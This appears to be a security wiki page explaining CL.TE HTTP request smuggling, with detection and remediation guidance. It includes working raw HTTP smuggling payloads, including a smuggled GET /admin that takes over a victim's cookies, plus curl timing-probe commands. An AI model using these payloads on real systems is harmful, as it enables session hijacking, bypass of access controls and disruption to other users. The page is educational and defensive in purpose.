# CL.TE-Request-Smuggling

CL.TE is the HTTP desync variant in which the front-end proxy frames a request using its `Content-Length` header while the back-end server frames the same bytes using `Transfer-Encoding: chunked`, so the tail of the body that the front-end forwarded is left unconsumed and becomes the opening bytes of the next request on that connection.

> [!warning] Authorized use only
> A successful CL.TE desync corrupts requests belonging to **other users of the target**. Probing can log real customers out, hand one user's response to another, or wedge a back-end connection pool. Only run these techniques against systems you own or have explicit, written authorisation to test — authorisation that names request smuggling specifically — and coordinate a testing window with the operator.

---

## Overview

The name reads left to right as *front-end.back-end*: the **C**ontent-**L**ength header is trusted by the front-end, the **T**ransfer-**E**ncoding header is trusted by the back-end. Both hops receive exactly the same bytes; they simply disagree about where the message body ends.

```text
Client ──(1 request, both CL and TE present)──> Front-end ──(reused keep-alive conn)──> Back-end
                                                trusts CL                              trusts TE
```

Because the front-end trusts `Content-Length`, it reads and forwards the *entire* declared body. Because the back-end trusts `Transfer-Encoding: chunked`, it stops the moment it reads the terminating `0` chunk — which the attacker deliberately places **early** in the body. Everything after that terminator was forwarded by the front-end but never consumed by the back-end. It sits in the back-end's socket buffer, and the back-end's HTTP parser interprets it as the beginning of the next request to arrive on that connection.

This is the most commonly encountered classic variant in the wild, largely because a great many front-ends were written to normalise on `Content-Length` for buffering and body-size-limit purposes, while modern application servers implement RFC 9112 §6.3 correctly and let `Transfer-Encoding` win.

> [!note] What the RFC actually says
> RFC 9112 §6.1 states that when a message is received with both a `Transfer-Encoding` and a `Content-Length` header field, "the Transfer-Encoding overrides the Content-Length", and that "an intermediary that chooses to forward the message MUST first remove the received Content-Length field and process the Transfer-Encoding prior to forwarding". A front-end that forwards both headers untouched is already non-compliant — the back-end being "right" is what creates the differential.

---

## The parsing disagreement

| | Front-end (proxy / LB / CDN / WAF) | Back-end (application server) |
| --- | --- | --- |
| Framing header honoured | `Content-Length` | `Transfer-Encoding: chunked` |
| Body terminates at | byte number *N* given by `Content-Length` | the `0\r\n\r\n` terminating chunk |
| Bytes forwarded | all *N* body bytes | — |
| Bytes consumed as this request | — | only up to and including the `0` chunk |
| Leftover | none | everything after the `0` chunk |
| Security consequence | it inspected/authorised the *whole* body | it executed a *different* request than the one inspected |

The leftover is the attack primitive. It is attacker-controlled, it is arbitrary-length, and it is prepended to somebody else's request.

---

## Anatomy of a CL.TE request

The minimal proof-of-concept. Every `\r\n` matters — the body byte count includes them.

```http
POST / HTTP/1.1
Host: vulnerable-website.com
Content-Length: 13
Transfer-Encoding: chunked

0

SMUGGLED
```

Written out with the line terminators explicit, the body is:

```text
0 \r \n \r \n S M U G G L E D
1 +2      +2 +        8        = 13 bytes
```

- `0\r\n` — a chunk header declaring a chunk of length zero: the **terminating chunk**.
- `\r\n` — the empty trailer section that closes the chunked body.
- `SMUGGLED` — eight bytes past the end of the chunked body. Not part of any chunk.

`Content-Length: 13` is set to exactly `len("0\r\n\r\nSMUGGLED")`, so the front-end reads all thirteen bytes and forwards them. Verify the arithmetic before you send:

```bash
python3 -c 'b=b"0\r\n\r\nSMUGGLED"; print(len(b))'
# 13
```

> [!important] Your tooling will break this payload
> Burp Repeater, `curl --data`, and almost every HTTP library recalculate `Content-Length` from the body you supply. That recalculation is precisely what destroys the attack. Disable "Update Content-Length" in Repeater, use `--data-binary` with `curl`, or emit the bytes over a raw socket. See [[Request-Smuggling-Tooling]].

### What each hop sees

**1. What the client sends** (one TCP write, exact bytes):

```http
POST / HTTP/1.1
Host: vulnerable-website.com
Content-Length: 13
Transfer-Encoding: chunked

0

SMUGGLED
```

**2. What the front-end forwards** — it counted 13 body bytes, found them all, considers the request complete and well-formed, applies its WAF rules to `POST /` with a 13-byte body, and passes everything through unchanged on a pooled connection:

```http
POST / HTTP/1.1
Host: vulnerable-website.com
Content-Length: 13
Transfer-Encoding: chunked

0

SMUGGLED
```

**3. What the back-end processes as request #1** — `Transfer-Encoding` wins, the `0` chunk ends the body, so the request it actually handles has an **empty** body:

```http
POST / HTTP/1.1
Host: vulnerable-website.com
Transfer-Encoding: chunked

0

```

**4. What is left in the back-end's buffer** — eight orphaned bytes with no request of their own:

```text
SMUGGLED
```

**5. What the next request on that connection becomes.** Some other user's request arrives at the front-end and is forwarded onto the same pooled connection. The back-end reads its buffer first:

```http
SMUGGLEDGET /home HTTP/1.1
Host: vulnerable-website.com
Cookie: session=VICTIM_SESSION_TOKEN
```

The victim's request line is now `SMUGGLEDGET /home HTTP/1.1`, which is invalid — the victim typically receives a `400 Bad Request` or `404`. That is the *proof*, not the *exploit*: it demonstrates that attacker bytes reached another user's request. Turning it into an exploit means smuggling a well-formed prefix instead of the literal string `SMUGGLED`.

---

## Making the prefix a real request

Replace `SMUGGLED` with a complete request line and headers, and the victim's request is appended to it as extra header lines rather than corrupting it. The classic use is reaching a path the front-end blocks:

```http
POST / HTTP/1.1
Host: vulnerable-website.com
Content-Length: 62
Transfer-Encoding: chunked

0

GET /admin HTTP/1.1
Host: vulnerable-website.com
Foo: x
```

Confirm the count:

```bash
python3 -c 'b=b"0\r\n\r\nGET /admin HTTP/1.1\r\nHost: vulnerable-website.com\r\nFoo: x"; print(len(b))'
# 62
```

The trailing `Foo: x` has **no** terminating `\r\n\r\n`. That is deliberate: the next request's own first line gets glued onto it, producing `Foo: xGET /home HTTP/1.1` — a junk header value that most parsers tolerate — and the victim's remaining headers (including their `Cookie`) complete the smuggled `GET /admin` request. The back-end therefore executes `/admin` **with the victim's session**, and the front-end never saw the string `/admin` at all.

Sequence on the back-end connection:

```text
conn #7  ← POST /        (attacker, empty body)      → 200, returned to attacker
conn #7  ← GET /admin    (smuggled, victim's cookies) → 200 admin page, returned to VICTIM
conn #7  ← <victim's real request is gone — consumed as headers>
```

Note the response mis-pairing: the admin page is delivered to the victim's browser, not the attacker's. Recovering the response for yourself requires response-queue poisoning, covered in [[Exploiting-Request-Smuggling]].

---

## Confirming a CL.TE desync

### Step 1 — timing probe (safe, no victim impact)

Send a request whose body the *front-end* truncates in a way that leaves the back-end's chunked parser waiting forever:

```http
POST / HTTP/1.1
Host: vulnerable-website.com
Content-Length: 4
Transfer-Encoding: chunked

1
A
X
```

The body as sent is `1\r\nA\r\nX` (7 bytes), but `Content-Length: 4` means the front-end forwards only the first four: `1\r\nA`. The back-end parses that as a one-byte chunk containing `A`, then blocks waiting for the CRLF and the next chunk header — which never arrive, because the front-end kept the rest. The connection stalls until the back-end's read timeout fires, typically 5–10 seconds against an instant baseline.

```bash
# Baseline first, then the probe. --data-binary keeps curl from mangling the body;
# -H 'Content-Length: 4' overrides curl's own calculation.
time curl -sk https://target.tld/ -o /dev/null -w '%{http_code}\n'          # baseline
time curl -sk https://target.tld/ \
  -H 'Transfer-Encoding: chunked' \
  -H 'Content-Length: 4' \
  --data-binary $'1\r\nA\r\nX' \
  -o /dev/null -w '%{http_code}\n'                                          # CL.TE probe
```

> [!caution] Timing alone is not proof
> A slow endpoint, a rate limiter, or a back-end that simply rejects the ambiguous request can all produce a delay. Treat a timing hit as a *candidate* and always confirm with step 2. The inverse probe for the other direction is in [[TE.CL-Request-Smuggling]]; the full decision tree is in [[Detecting-Request-Smuggling]].

### Step 2 — differential confirmation on a shared connection

Pipeline two requests over a single connection: your smuggling request, then a benign probe. If the probe's response changes in a way only the smuggled prefix can explain, the desync is real.

Attack request:

```http
POST /search HTTP/1.1
Host: vulnerable-website.com
Content-Length: 50
Transfer-Encoding: chunked

0

GET /404-does-not-exist HTTP/1.1
X-Ignore: X
```

Check it, as always:

```bash
python3 -c 'b=b"0\r\n\r\nGET /404-does-not-exist HTTP/1.1\r\nX-Ignore: X"; print(len(b))'
# 50
```

Follow-up request on the **same connection**:

```http
GET / HTTP/1.1
Host: vulnerable-website.com

```

A vulnerable target answers the follow-up `GET /` with the **404** produced by the smuggled `/404-does-not-exist`, because the smuggled prefix consumed the follow-up's request line. Send the pair twice; a non-vulnerable target returns `200` both times.

Use a target path you control or one that is provably harmless. Never smuggle a state-changing request during confirmation.

---

## Impact

| Outcome | Mechanism | Severity driver |
| --- | --- | --- |
| Front-end control bypass | The WAF/proxy authorised `POST /`; the back-end executed the smuggled `GET /admin` it never inspected | Any front-end-enforced authorisation, path allowlist or WAF rule becomes advisory |
| Session hijack via victim credentials | The victim's `Cookie` header completes the attacker's smuggled request line | Attacker actions execute as arbitrary logged-in users |
| Request capture / credential theft | Smuggle a `POST` whose body absorbs the next request, then read it back from a reflecting sink | Cookies, `Authorization` headers, CSRF tokens |
| Response-queue poisoning | Persistent one-off desync per connection; responses shift by one for every subsequent user | Sustained cross-user data disclosure |
| Web cache poisoning | The smuggled response is cached under a victim URL's cache key | Stored XSS or redirect served to every visitor |
| Denial of service | Corrupted requests return `400`/`404` to real users; pools wedge | Availability impact even from "just probing" |

---

## Detection

### Front-end (proxy / CDN / LB) logs

- Requests carrying **both** `Content-Length` and `Transfer-Encoding` — the single highest-signal indicator. A compliant intermediary should already be stripping `Content-Length` per RFC 9112 §6.1; if your access log can still see both, log and alert on it.
- `POST` requests to endpoints that normally receive small bodies but whose `Content-Length` is suspiciously precise and small (13, 62, 4 …) with a chunked body.
- A burst of requests from one source with body sizes that differ by a byte or two — the attacker is walking the count to find the exact boundary.
- Latency spikes: a normally sub-100 ms endpoint suddenly returning at 5–10 s is the timing probe's signature. Baseline median latency per endpoint so this stands out.

### Back-end (application server) logs

The definitive evidence is a **request with no matching client**:

- The back-end logs *more* logical requests on a connection than the front-end forwarded onto it. Instrument both hops with a per-connection request counter and reconcile.
- A back-end log line for a path (`/admin`) that appears in **no** front-end log line at the correlating timestamp. If your front-end injects a request-ID header, the smuggled request will be missing it entirely — a request ID gap is a smoking gun.
- Malformed request lines such as `SMUGGLEDGET /home HTTP/1.1`, or header values that swallowed a request line (`Foo: xGET /home HTTP/1.1`).
- `400 Bad Request` responses attributed to real, authenticated users who did nothing unusual, clustered in time.
- Source-IP attribution anomalies: the smuggled request inherits the connection's identity, so it is logged with the *front-end's* IP and often a victim's cookies — an implausible pairing.

### Network / WAF signatures

- Chunk size lines that are not valid hex, or bodies that end mid-chunk.
- `Transfer-Encoding` present on a request where the declared `Content-Length` does not equal the true chunked-body length.
- Any request where the byte count after the terminating `0\r\n\r\n` chunk is non-zero.

---

## Remediation

Fix the ambiguity, not the payload. Blocklisting the string `SMUGGLED` accomplishes nothing.

1. **Reject ambiguous requests at the first hop.** Any request presenting both `Content-Length` and `Transfer-Encoding`, or duplicate instances of either, should be answered `400 Bad Request` and the connection closed. Do not attempt to guess intent. This single control eliminates CL.TE outright.
2. **Normalise before forwarding.** RFC 9112 §6.1 requires an intermediary that forwards such a message to remove `Content-Length` and process `Transfer-Encoding` first. Better still, have the front-end fully de-chunk the body and emit a single, accurate `Content-Length` downstream, so the back-end has nothing to disagree about.
3. **Use HTTP/2 end to end.** HTTP/2's length-prefixed binary framing removes the CL/TE ambiguity entirely. The desync surface only exists where a hop downgrades h2 to HTTP/1.1 — see [[HTTP-2-Desync-Attacks]] for what replaces it if you cannot remove the downgrade.
4. **Disable back-end connection reuse**, or scope each pooled connection to a single downstream request. This does not fix the parser differential, but it removes the *cross-user* blast radius: a leftover prefix can only ever contaminate the attacker's own follow-up.
5. **Run the same parser on both hops.** Most real-world smuggling bugs are vendor-pairing bugs (a proxy from one project in front of an app server from another), not a single "wrong" implementation. Where you cannot unify the implementation, unify the RFC compliance mode and test the pair explicitly.
6. **Close the connection on any framing anomaly.** If a hop detects an invalid chunk size, a trailing byte after the terminating chunk, or a body/`Content-Length` mismatch, tear the connection down rather than reset the parser — a reset parser is exactly what leaves the leftover addressable.
7. **Strip client-supplied framing headers at the trust boundary.** `Transfer-Encoding`, `Content-Length` and `Connection` are hop-by-hop or framing-critical; never forward a client's version of them unexamined.

---

## References

- [PortSwigger Web Security Academy — HTTP request smuggling](https://portswigger.net/web-security/request-smuggling)
- [PortSwigger Web Security Academy — Finding HTTP request smuggling vulnerabilities](https://portswigger.net/web-security/request-smuggling/finding)
- [PortSwigger Research — James Kettle, "HTTP Desync Attacks: Request Smuggling Reborn" (2019)](https://portswigger.net/research/http-desync-attacks-request-smuggling-reborn)
- [RFC 9112 §6.1 — Transfer-Encoding](https://www.rfc-editor.org/rfc/rfc9112#section-6.1)
- [RFC 9112 §6.3 — Message Body Length](https://www.rfc-editor.org/rfc/rfc9112#section-6.3)
- [CWE-444 — Inconsistent Interpretation of HTTP Requests](https://cwe.mitre.org/data/definitions/444.html)
- [OWASP WSTG — Testing for HTTP Splitting/Smuggling (WSTG-INPV-15)](https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/07-Input_Validation_Testing/15-Testing_for_HTTP_Splitting_Smuggling)

---

## Related

- [[HTTP-Request-Smuggling]] — the module hub covering the framing root cause and every variant.
- [[TE.CL-Request-Smuggling]] — the mirror-image variant where the front-end trusts chunked encoding instead.
- [[TE.TE-Request-Smuggling]] — obfuscating `Transfer-Encoding` so one hop stops seeing it, collapsing into CL.TE.
- [[Detecting-Request-Smuggling]] — the full probing methodology and decision tree for choosing a variant.
- [[Exploiting-Request-Smuggling]] — turning a confirmed desync into control bypass, request capture and queue poisoning.
- [[Request-Smuggling-Tooling]] — Burp Repeater setup, `smuggler.py` and raw-socket delivery.
- [[HTTP-2-Desync-Attacks]] — how the same disagreement returns through h2-to-h1 downgrade.
- [[Web-Cache-Poisoning]] — caching a smuggled response under a victim's cache key.
- [[HTTP-Host-Header-Attacks]] — sibling parser-differential family with the same ambiguity root cause.
- [[Burp-Suite]] — disabling automatic `Content-Length` recalculation and single-connection sequencing.
